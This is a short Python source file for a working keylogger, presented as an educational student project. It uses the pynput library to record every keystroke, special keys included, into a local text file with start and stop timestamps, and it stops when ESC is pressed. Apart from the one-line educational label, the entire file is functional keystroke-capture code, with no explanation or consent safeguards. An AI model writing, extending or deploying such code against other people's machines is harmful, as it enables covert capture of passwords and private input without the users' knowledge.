# Simple Keylogger
# Purpose: Educational / Cybersecurity Learning
# Author: Student Project

from pynput import keyboard
from datetime import datetime

# File to save keystrokes
log_file = "keylog.txt"

# Write start time
with open(log_file, "a") as file:
    file.write("\n\n--- Keylogger Started at {} ---\n".format(datetime.now()))

def on_press(key):
    try:
        # If normal key is pressed
        with open(log_file, "a") as file:
            file.write(key.char)
    except AttributeError:
        # If special key is pressed
        with open(log_file, "a") as file:
            file.write(" [" + str(key) + "] ")

def on_release(key):
    # Stop keylogger when ESC is pressed
    if key == keyboard.Key.esc:
        with open(log_file, "a") as file:
            file.write("\n--- Keylogger Stopped ---\n")
        return False

# Start listening to keyboard
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
  